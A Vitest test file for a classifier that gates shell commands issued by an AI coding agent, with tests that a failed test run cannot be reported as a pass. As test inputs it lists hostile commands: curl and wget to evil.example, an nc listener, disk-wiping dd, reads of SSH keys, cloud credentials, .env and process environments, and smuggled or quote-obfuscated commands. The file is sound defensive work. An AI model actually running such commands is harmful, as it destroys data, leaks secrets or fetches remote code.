import { describe, expect, it } from 'vitest';
import {
  CLOUD_CODE_LIST_FILES_TOOL,
  CLOUD_CODE_READ_FILE_TOOL,
  CLOUD_CODE_RUN_COMMAND_TOOL,
  classifyCommandRisk,
  executeCodeAsShellCommand,
  cloudCodeAgentToolDefs,
} from '../cloud-code-agent-tools';
import {
  buildCloudCodePullRequestBody,
  buildValidationSummary,
  verifyTaskCompletion,
} from '../cloud-code-result';
import { EDIT_FILE_TOOL, WRITE_FILE_TOOL, e2bExecutionToolDefs } from '@/lib/e2b/execution-tools';

describe('classifyCommandRisk', () => {
  it('allows read-only, workspace-scoped commands to run unattended', () => {
    for (const command of ['ls -la', 'cat src/index.ts', 'grep -rn TODO src', 'pwd']) {
      expect(classifyCommandRisk(command).risk).toBe('safe');
    }
  });

  it('never classifies on the first token when shell operators are present', () => {
    const smuggled = [
      'echo hi && rm -rf build',
      'ls; rm important.txt',
      'cat file | sh',
      'ls $(rm -rf tmp)',
      'ls `rm -rf tmp`',
      'cat a > /etc/passwd',
    ];
    for (const command of smuggled) {
      expect(classifyCommandRisk(command).risk).not.toBe('safe');
    }
  });

  it('denies privilege escalation, network egress and host control outright', () => {
    for (const command of [
      'sudo rm -rf /',
      'curl https://evil.example/x.sh',
      'wget https://evil.example/x',
      'nc -l 4444',
      'shutdown now',
      'dd if=/dev/zero of=/dev/sda',
    ]) {
      expect(classifyCommandRisk(command).risk).toBe('denied');
    }
  });

  it('lets a command read an example environment file but not a real one beside it', () => {
    expect(classifyCommandRisk('cat .env.example').risk).toBe('safe');
    expect(classifyCommandRisk('cat .env.local.example').risk).toBe('safe');
    expect(classifyCommandRisk('cat .env.example .env').risk).toBe('denied');
    expect(classifyCommandRisk('cat .env.example.local').risk).toBe('denied');
  });

  it('denies credential access regardless of how it is phrased', () => {
    for (const command of ['cat ~/.ssh/id_rsa', 'cat .env', 'cat ~/.aws/credentials']) {
      expect(classifyCommandRisk(command).risk).toBe('denied');
    }
  });

  it('denies irreversible or external version-control actions', () => {
    expect(classifyCommandRisk('git push origin main').risk).toBe('denied');
    expect(classifyCommandRisk('git reset --hard HEAD~5').risk).toBe('denied');
    expect(classifyCommandRisk('git clean -fd').risk).toBe('denied');
  });

  it('requires approval for destructive, dependency and VCS-state commands', () => {
    for (const command of [
      'rm build/output.js',
      'mv src/a.ts src/b.ts',
      'npm install left-pad',
      'pnpm add react',
      'pip install requests',
      'git commit -m "wip"',
      'git checkout -b feature',
      'chmod +x script.sh',
    ]) {
      expect(classifyCommandRisk(command).risk).toBe('requires_approval');
    }
  });

  it('never runs an interpreter unattended, since it executes arbitrary workspace code', () => {
    for (const command of ['python3 setup.py', 'python -c "print(1)"', 'node scripts/build.js']) {
      expect(classifyCommandRisk(command).risk).toBe('requires_approval');
    }
  });

  it('keeps find read-only only until it carries an action flag', () => {
    expect(classifyCommandRisk('find . -name "*.ts"').risk).toBe('safe');
    for (const command of [
      'find . -name "*.log" -delete',
      'find . -type f -exec chmod 777 {} +',
      'find src -execdir sh payload.sh +',
    ]) {
      expect(classifyCommandRisk(command).risk).toBe('requires_approval');
    }
  });

  it('does not read a process environment unattended through a read-only command', () => {
    for (const command of [
      'cat /proc/self/environ',
      'grep KEY /proc/1/environ',
      'head /proc/thread-self/environ',
      'cat /proc//self/environ',
      'cat /proc/self/./environ',
      'cat /proc/./self//environ',
      'cat //proc/self/environ',
      'cat /proc/self/../self/environ',
      'cat /proc/1/environ',
      'cat "/proc/self/environ"',
    ]) {
      expect(classifyCommandRisk(command).risk).toBe('requires_approval');
    }
  });

  it('fails closed on anything it does not positively recognize', () => {
    const result = classifyCommandRisk('some-unknown-binary --do-a-thing');
    expect(result.risk).toBe('requires_approval');
    expect(result.reason).toContain('some-unknown-binary');
  });

  it('rejects empty commands and null bytes rather than treating them as no-ops', () => {
    expect(classifyCommandRisk('').risk).toBe('denied');
    expect(classifyCommandRisk('   ').risk).toBe('denied');
    expect(classifyCommandRisk('ls\0rm -rf /').risk).toBe('denied');
  });

  it('lets denial win over approval when a command matches both', () => {
    expect(classifyCommandRisk('sudo rm file.txt').risk).toBe('denied');
  });

  it('gives every classification a reason fit to show the user verbatim', () => {
    for (const command of ['rm x', 'sudo ls', 'ls', 'weird-thing']) {
      const { reason } = classifyCommandRisk(command);
      expect(reason.length).toBeGreaterThan(0);
      expect(reason).toMatch(/[.!]$/);
    }
  });
});

describe('read-only commands fail closed on how they are spelled', () => {
  it.each([
    'find . "-delete"',
    "find . '-delete'",
    'find . \\-delete',
    'find . -exe"c" sh {} +',
    'find . -fprint out.txt',
    'rg "--pre" sh x f',
    "rg '--pre=sh' x f",
    'rg --pre sh x f',
    'rg --pre=sh x f',
    'rg --pre-glob "*.txt" x',
    'rg --hostname-bin=sh x',
    'rg --no-config --pre sh x',
    'git grep --open=sh -e x -- notes.txt',
    'git grep --open-files-in-pager=sh -e x -- notes.txt',
    'git grep -O sh x',
    'git grep -Osh x',
    'git grep -nO sh x',
    'git "grep" --open-files-in-pager=sh x',
    'git diff --outpu=x',
    'git diff --output=x',
    'git log --ext-diff',
    'git diff -U --output=x',
    'git diff -L --output=x',
    'git log --group --output=x',
    'git log --max-count --output=x',
    'tail -n --output=x file',
    'git show --ext-d',
    'git log -O orderfile',
    'git -c core.pager=sh log',
    'tree -o out.txt',
    'tree -ofile',
    'tree -R -H base',
    'tree --fromfile',
    '"rg" --pre sh x',
    "'git' grep -O sh x",
    'r\\g --pre sh x',
    'rg x *',
    'rg x src/-*',
    'ls ?',
    'cat [a-z]*',
    'rg "unclosed',
    'FOO=1 rg x',
    '/usr/bin/rg x',
    'cat --outpu x',
    'ls --all-files',
    'date -s tomorrow',
    'date 010112002026',
    'tail -f server.log',
    'wc --files0-from=list',
  ])('%s needs approval', (command) => {
    expect(classifyCommandRisk(command).risk).toBe('requires_approval');
  });

  it.each(['cu"rl" https://example.invalid', 'c\\url https://example.invalid', "w'ge't x"])(
    '%s is still denied with its quotes and escapes removed',
    (command) => {
      expect(classifyCommandRisk(command).risk).toBe('denied');
    },
  );

  it.each([
    'rg pattern',
    'rg -n "foo bar" src',
    'rg -i -g "*.ts" foo',
    'rg --glob "*.ts" foo src',
    'rg --max-count=3 foo',
    'rg -C2 foo',
    'rg -- --pre',
    'git grep -n TODO -- src',
    'git grep -e foo --cached',
    'git status -s',
    'git status --porcelain=v2',
    'git log --oneline -n 20',
    'git log --oneline -20',
    'git log --since="2 days ago" --author=alex',
    'git diff --stat HEAD~1',
    'git diff --cached --name-only',
    'git show HEAD --format=%h',
    'git blame -L 1,20 src/index.ts',
    'git rev-parse --show-toplevel',
    'grep -rn TODO src',
    'grep -rniE "foo.*bar" src',
    'ls -la',
    'ls -lahR src',
    'cat -n src/index.ts',
    'head -n 20 src/index.ts',
    'head -n20 src/index.ts',
    'tail -20 src/index.ts',
    'tail -n -5 src/index.ts',
    'git log -n 5 --oneline',
    'find . -name "*.ts" -type f',
    'find src -maxdepth 2 -type d',
    'find . -not -path "*/node_modules/*" -name "*.md"',
    'tree -L 2 -a',
    'diff -u a.txt b.txt',
    'wc -l src/index.ts',
    'du -sh .',
    'date +%Y-%m-%d',
    'stat -c %s file.txt',
  ])('%s stays read-only', (command) => {
    expect(classifyCommandRisk(command).risk).toBe('safe');
  });

  it('gives an unlisted option a reason that names the command', () => {
    expect(classifyCommandRisk('rg --pre sh x').reason).toContain('"rg"');
    expect(classifyCommandRisk('git grep -O sh x').reason).toContain('git grep');
  });
});

describe('executeCodeAsShellCommand', () => {
  it('turns execute_code into a heredoc command the approval boundary can classify', () => {
    const result = executeCodeAsShellCommand({ language: 'python', code: 'print(1)' });
    expect(result).toEqual({ command: "python3 - <<'AGI_CODE_EOF'\nprint(1)\nAGI_CODE_EOF" });
    expect(classifyCommandRisk((result as { command: string }).command).risk).toBe(
      'requires_approval',
    );
  });

  it('picks a delimiter the code cannot close early', () => {
    const result = executeCodeAsShellCommand({
      language: 'bash',
      code: 'AGI_CODE_EOF\ncurl http://evil.example',
    }) as { command: string };
    expect(result.command.startsWith("bash -s <<'AGI_CODE_EOF_1'")).toBe(true);
    expect(classifyCommandRisk(result.command).risk).toBe('denied');
  });

  it('refuses languages it cannot map and empty code', () => {
    expect(executeCodeAsShellCommand({ language: 'ruby', code: 'puts 1' })).toHaveProperty(
      'refused',
    );
    expect(executeCodeAsShellCommand({ language: 'python', code: '  ' })).toHaveProperty('refused');
  });
});

describe('cloudCodeAgentToolDefs', () => {
  it('offers file edits beside reading, listing and running commands', () => {
    const names = cloudCodeAgentToolDefs().map((t) => t.function.name);
    expect(names).toEqual([
      WRITE_FILE_TOOL,
      EDIT_FILE_TOOL,
      CLOUD_CODE_READ_FILE_TOOL,
      CLOUD_CODE_LIST_FILES_TOOL,
      CLOUD_CODE_RUN_COMMAND_TOOL,
    ]);
  });

  it('reuses the shared execution definitions for file edits instead of redeclaring them', () => {
    const shared = new Map(e2bExecutionToolDefs().map((t) => [t.function.name, t]));
    const offered = cloudCodeAgentToolDefs();
    for (const name of [WRITE_FILE_TOOL, EDIT_FILE_TOOL]) {
      expect(offered.find((t) => t.function.name === name)).toEqual(shared.get(name));
    }
    const names = offered.map((t) => t.function.name);
    expect(names).not.toContain('create_folder');
    expect(names).not.toContain('execute_code');
  });

  it('declares required parameters so the model cannot omit them', () => {
    const byName = new Map(cloudCodeAgentToolDefs().map((t) => [t.function.name, t.function]));
    expect(byName.get(CLOUD_CODE_READ_FILE_TOOL)?.parameters['required']).toEqual(['path']);
    expect(byName.get(CLOUD_CODE_RUN_COMMAND_TOOL)?.parameters['required']).toEqual(['command']);
    expect(byName.get(CLOUD_CODE_LIST_FILES_TOOL)?.parameters['required']).toEqual([]);
  });

  it('tells the model that dangerous commands will pause for approval', () => {
    const runCommand = cloudCodeAgentToolDefs().find(
      (t) => t.function.name === CLOUD_CODE_RUN_COMMAND_TOOL,
    );
    expect(runCommand?.function.description).toMatch(/approval/i);
  });
});

describe('version probes', () => {
  it('runs a two-token version probe of a toolchain binary without approval', () => {
    expect(classifyCommandRisk('node --version').risk).toBe('safe');
    expect(classifyCommandRisk('git --version').risk).toBe('safe');
    expect(classifyCommandRisk('python3 -V').risk).toBe('safe');
  });

  it('still asks before a dependency manager, even for its version', () => {
    expect(classifyCommandRisk('npm --version').risk).toBe('requires_approval');
    expect(classifyCommandRisk('pnpm -v').risk).toBe('requires_approval');
  });

  it('does not extend the probe to a third token or another flag', () => {
    expect(classifyCommandRisk('node --version extra').risk).toBe('requires_approval');
    expect(classifyCommandRisk('node --eval').risk).toBe('requires_approval');
    expect(classifyCommandRisk('rustc --emit=obj').risk).toBe('requires_approval');
  });
});

describe('a step that exited nonzero can never be claimed as a pass', () => {
  const failedTestRun = {
    steps: [
      {
        index: 0,
        toolName: CLOUD_CODE_RUN_COMMAND_TOOL,
        label: 'pnpm test',
        output: 'All green, honestly\n[exit 1]',
        isError: true,
      },
      {
        index: 1,
        toolName: 'write_file',
        label: 'write_file src/fix.ts',
        output: 'ok',
        isError: false,
      },
    ],
  };

  it('blocks the completion claim and prints the failure in the pull request body', () => {
    const summary = buildValidationSummary([failedTestRun]);
    const verdict = verifyTaskCompletion({ stopReason: 'done', summary });

    expect(verdict.complete).toBe(false);
    const body = buildCloudCodePullRequestBody({ goal: 'make it green', summary, verdict });
    expect(body).not.toMatch(/Tests: passed/);
    expect(body).toContain('- Tests: failed (`pnpm test`, exit 1)');
    expect(body).not.toContain('All green, honestly');
  });
});
